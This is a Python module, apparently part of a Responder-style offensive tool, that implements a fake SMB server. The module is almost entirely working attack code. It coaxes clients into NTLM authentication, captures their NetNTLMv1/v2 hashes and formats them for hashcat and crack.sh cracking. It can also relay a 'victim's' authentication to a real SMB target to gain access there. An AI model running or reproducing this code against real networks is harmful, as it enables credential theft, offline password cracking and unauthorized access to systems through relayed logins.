"""Minimal async SMB server: SMB1->SMB2 dialect switch, SMB2 NEGOTIATE,
SESSION_SETUP with NTLM challenge; capture mode (own Type2) and relay mode
(native forwarder to an SMB target -- no impacket needed). Stdlib only."""
import asyncio
import os
import struct

from . import ntlm

SMB2_NEGOTIATE, SMB2_SESSION_SETUP, SMB2_TREE_CONNECT = 0, 1, 3
STATUS_OK = 0x00000000
STATUS_MORE_PROCESSING = 0xC0000016
STATUS_LOGON_FAILURE = 0xC000006D


def smb2_header(status, command, msgid, session=0, flags=0x00000001):
    """64-byte SMB2 response header (incl. NextCommand -- easy to drop!)."""
    return (b"\xfeSMB"
            + struct.pack("<HHIHHIIQIIQ",
                          64, 0, status, command, 1, flags, 0,
                          msgid, 0, 0, session)
            + b"\x00" * 16)


def smb1_dialect_switch(idx):
    """SMB1 NEGOTIATE reply selecting an SMB2 dialect (MS-SMB2 2.2.4):
    17 words / 34 bytes params, CAP_EXTENDED_SECURITY set, data = GUID +
    SPNEGO NegTokenInit. Client then re-negotiates in SMB2 on same socket."""
    hdr = (b"\xffSMB" + b"\x72" + struct.pack("<I", 0)
           + b"\x80" + struct.pack("<HH", 0x0001, 0x8001)
           + b"\x00" * 8 + struct.pack("<HHHHH", 0, 0xFFFF, 0, 0, 0))
    assert len(hdr) == 32, len(hdr)
    blob = ntlm.spnego_negtokeninit()
    words = (struct.pack("<H", idx) + b"\x01"                  # DialectIdx, SecMode
             + struct.pack("<HH", 50, 1)                        # MaxMpx, MaxVcs
             + struct.pack("<I", 0x100000) + struct.pack("<I", 0x100000)
             + struct.pack("<II", 0, 0x80000000)                # SessionKey, Caps
             + struct.pack("<II", 0, 0)                         # Low/HighDateTime
             + struct.pack("<H", 0) + b"\x00")                  # TZ, ChLen
    assert len(words) == 34, len(words)
    params = b"\x11" + words                        # WC, then words (no PC field)
    data = struct.pack("<H", 16 + len(blob)) + os.urandom(16) + blob
    return hdr + params + data


def smb2_negotiate_response(msgid, dialect=0x0202):
    """MS-SMB2 2.2.3 response (65-byte struct): SecurityMode@2, Dialect@4,
    Guid@8, times@40/48, secblob@56/58 = offset 128 (64 hdr + 64 body),
    SPNEGO NegTokenInit offering NTLMSSP."""
    blob = ntlm.spnego_negtokeninit()
    body = (struct.pack("<HHHH", 65, 0x0001, dialect, 0)  # signing enabled
            + os.urandom(16)
            + struct.pack("<IIII", 0, 0x100000, 0x100000, 0x100000)
            + struct.pack("<QQ", 0, 0)
            + struct.pack("<HHI", 128, len(blob), 0))
    assert len(body) == 64, len(body)
    return smb2_header(STATUS_OK, SMB2_NEGOTIATE, msgid) + body + blob


def parse_negotiate_dialects(data):
    """SMB2 NEGOTIATE request -> list of offered dialect u16s.
    Dialect array sits at 64+28 for <=3.0.2 requests; only 3.1.1 requests
    carry NegotiateContext* fields there (array then at 64+36). Sniff which
    layout applies by checking whether u16@92 is a known dialect."""
    if len(data) < 96:
        return []
    count = struct.unpack("<H", data[66:68])[0]
    known = (0x02FF, 0x0202, 0x0210, 0x0300, 0x0302, 0x0311)
    off = 92 if (len(data) >= 94
                 and struct.unpack("<H", data[92:94])[0] in known) else 100
    out = []
    for i in range(count):
        p = off + i * 2
        if p + 2 <= len(data):
            out.append(struct.unpack("<H", data[p:p + 2])[0])
    return out


def pick_dialect(dias):
    """Lowest offered dialect that avoids SMB 3.1.1 negotiate-context
    handling; 2.???/0x02ff answers as plain 2.002."""
    for want in (0x0202, 0x0210, 0x0300, 0x0302):
        if want in dias or 0x02ff in dias:
            return want
    return 0x0202


def smb2_session_setup_response(status, msgid, session, blob):
    body = struct.pack("<HHHH", 9, 0, 72, len(blob)) + blob
    return smb2_header(status, SMB2_SESSION_SETUP, msgid, session) + body


def parse_smb1_dialects(data):
    """Dialect list from an SMB1 NEGOTIATE request -> [(name, index)].
    Robust to the alignment byte before ByteCount: dialect buffer is a run
    of 0x02<len-str\\x00> entries; scan for the first marker."""
    pos = data.find(b"\x02", 33)
    idx, out = 0, []
    while pos >= 0 and pos < len(data) and data[pos] == 0x02:
        nul = data.find(b"\x00", pos + 1)
        if nul < 0:
            break
        out.append((data[pos + 1:nul], idx))
        pos = nul + 1
        idx += 1
    return out


def parse_session_setup(data):
    """SMB2 SESSION_SETUP request -> (msgid, session, blob)."""
    msgid = struct.unpack("<Q", data[24:32])[0]
    session = struct.unpack("<Q", data[40:48])[0]
    if len(data) < 82:
        return msgid, session, b""
    # MS-SMB2 2.2.5: SecBufferOffset @76, Length @78 (PrevSessionId @80)
    off, ln = struct.unpack("<HH", data[76:80])
    return msgid, session, data[off:off + ln]


class NbssStream:
    """NetBIOS-style framing (4-byte header: type + 24-bit length).
    Data frames on BOTH 139 and 445 use type 0x00 -- there is no 0xFE frame
    type (0xFE is the SMB2 magic that follows the header). 139-only frames:
    0x81 session request (answered), 0x85 keep-alive (ignored)."""

    def __init__(self, reader, writer):
        self.r, self.w = reader, writer

    async def recv(self):
        raw = await self.r.readexactly(4)
        typ, ln = raw[0], int.from_bytes(raw[1:4], "big")
        if typ == 0x81:                      # NBT session request
            self.w.write(b"\x82\x00\x00\x00")
            await self.w.drain()
            return await self.recv()
        if typ == 0x85:                      # keep-alive
            return 0x85, b""
        return typ, (await self.r.readexactly(ln) if ln else b"")

    async def send(self, payload):
        self.w.write(b"\x00" + len(payload).to_bytes(3, "big") + payload)
        await self.w.drain()


class CaptureSink:
    """Holds the precomputed SPNEGO Type2 and records captured Type3s."""

    def __init__(self, challenge, outdir=".", type2=None):
        self.challenge = challenge
        self.outdir = outdir
        self.captures = []
        self.type2 = type2 or ntlm.spnego_negtokenresp(
            ntlm.build_type2(challenge))

    async def record(self, d):
        self.captures.append(d)
        print("\n[+] CAPTURED  %s\\%s (host=%s)" % (d["domain"], d["user"],
                                                    d["host"]))
        if ntlm.is_v2(d["nt"]):
            line = ntlm.format_v2(d["user"], d["domain"], d["nt"],
                                  self.challenge)
            print("    NetNTLMv2  hashcat -m 5600: %s" % line)
            self._append("hashes_netntlmv2.txt", line + "\n")
        else:
            line = ntlm.format_v1(d["user"], d["domain"], d["lm"], d["nt"],
                                  self.challenge)
            print("    NetNTLMv1  hashcat -m 5500: %s" % line)
            self._append("hashes_netntlmv1_5500.txt", line + "\n")
            cts, ct3, cracksh = ntlm.split_v1_des(d["nt"], self.challenge)
            self._append("14000.hash", "\n".join(cts) + "\n")
            print("    DES split  hashcat -m 14000: %s  (CT3=%s free)"
                  % (" ".join(cts), ct3))
            print("    crack.sh:  %s" % cracksh)

    def _append(self, name, text):
        with open(os.path.join(self.outdir, name), "a") as f:
            f.write(text)


class CaptureConnection:
    """Capture mode: we own the challenge; auth always 'fails' at the end."""

    def __init__(self, stream, sink):
        self.s, self.sink = stream, sink

    async def run(self):
        type2 = self.sink.type2          # precomputed (flags/AV per CLI)
        while True:
            try:
                typ, data = await self.s.recv()
            except (asyncio.IncompleteReadError, ConnectionError):
                return
            if typ != 0x00 or len(data) < 4:
                continue
            if data[:4] == b"\xffSMB":                    # SMB1 negotiate
                if b"SMB 2.???" in data:
                    # Responder-proven flow against this box's redirector:
                    # answer the SMB1 offer directly as an SMB2 negotiate
                    # (DialectRevision 0x02ff); client re-negotiates in SMB2.
                    await self.s.send(smb2_negotiate_response(0, 0x02ff))
                    continue
                dias = parse_smb1_dialects(data)
                pick = next((i for n, i in dias if n == b"SMB 2.002"), None)
                if pick is None:
                    print("[!] pure-SMB1 client, unsupported")
                    return
                await self.s.send(smb1_dialect_switch(pick))
                continue
            if data[:4] != b"\xfeSMB":
                continue
            command = struct.unpack("<H", data[12:14])[0]
            if command == SMB2_NEGOTIATE:
                msgid = struct.unpack("<Q", data[24:32])[0]
                await self.s.send(smb2_negotiate_response(
                    msgid, pick_dialect(parse_negotiate_dialects(data))))
            elif command == SMB2_SESSION_SETUP:
                msgid, session, blob = parse_session_setup(data)
                t, msg = ntlm.find_ntlm(blob)
                if t == 3 and msg:
                    d = ntlm.parse_type3(msg)
                    if d and len(d["nt"]) >= 24:
                        await self.sink.record(d)
                    await self.s.send(smb2_session_setup_response(
                        STATUS_LOGON_FAILURE, msgid, session, b""))
                    return
                await self.s.send(smb2_session_setup_response(
                    STATUS_MORE_PROCESSING, msgid, session, type2))


class RelayConnection:
    """Relay mode: forward the victim's SMB2 auth to a real SMB target.
    We translate SMB1-negotiate clients via the dialect switch first."""

    def __init__(self, victim_stream, target_reader, target_writer):
        self.v = victim_stream
        self.tr, self.tw = target_reader, target_writer

    async def _t_send(self, payload):
        # direct-TCP (445) data frames use NBSS type 0x00
        self.tw.write(b"\x00" + len(payload).to_bytes(3, "big") + payload)
        await self.tw.drain()

    async def _t_recv(self):
        raw = await self.tr.readexactly(4)
        ln = int.from_bytes(raw[1:4], "big")
        return await self.tr.readexactly(ln) if ln else b""

    async def _fwd_request(self, data):
        """Forward victim request body to target under a fresh request header
        (echo target msgids), then return target's response SMB2 packet."""
        msgid = struct.unpack("<Q", data[24:32])[0]
        # responses pass through untouched, so the victim holds the TARGET's
        # session id -- forward it verbatim (sid=0 breaks IOCTL etc. server-side)
        session = struct.unpack("<Q", data[40:48])[0]
        hdr = bytearray(smb2_header(0, struct.unpack("<H", data[12:14])[0],
                                    msgid, session, flags=0))
        hdr[32:40] = data[32:40]      # keep victim's ProcessId + TreeId
        req = bytes(hdr) + data[64:]
        await self._t_send(req)
        resp = await self._t_recv()
        # echo the victim's msgid back; the target's header (flags incl.
        # SERVER_TO_REDIR @16) is already server->client shaped
        if len(resp) >= 64:
            resp = resp[:24] + struct.pack("<Q", msgid) + resp[32:]
        return resp

    async def run(self):
        while True:
            try:
                typ, data = await self.v.recv()
            except (asyncio.IncompleteReadError, ConnectionError):
                return
            if typ != 0x00 or len(data) < 4:
                continue
            if data[:4] == b"\xffSMB":
                if b"SMB 2.???" in data:
                    await self.v.send(smb2_negotiate_response(0, 0x02ff))
                    continue
                dias = parse_smb1_dialects(data)
                pick = next((i for n, i in dias if n == b"SMB 2.002"), None)
                if pick is None:
                    return
                await self.v.send(smb1_dialect_switch(pick))
                continue
            if data[:4] != b"\xfeSMB":
                continue
            command = struct.unpack("<H", data[12:14])[0]
            resp = await self._fwd_request(data)
            status = struct.unpack("<I", resp[8:12])[0] if len(resp) > 24 \
                else 0
            if command == SMB2_SESSION_SETUP and status == STATUS_OK:
                print("[+] RELAYED authentication ACCEPTED by target")
            await self.v.send(resp)


async def serve(bind_ip, ports, handler_factory, peers):
    servers = []
    for port in ports:
        async def on_conn(r, w, _p=port):
            peer = w.get_extra_info("peername")
            print("[*] connection from %s:%d" % peer)
            stream = NbssStream(r, w)
            try:
                # handler_factory is sync: it returns run(); () -> coroutine
                await handler_factory(stream, peer)()
            except Exception as e:
                if os.environ.get("R2R_DEBUG"):
                    import traceback
                    traceback.print_exc()
                print("[!] %s: %s" % (peer[0], e))
            finally:
                w.close()
        srv = await asyncio.start_server(on_conn, bind_ip, port)
        servers.append(srv)
        print("[*] listening on %s:%d" % (bind_ip, port))
    return servers
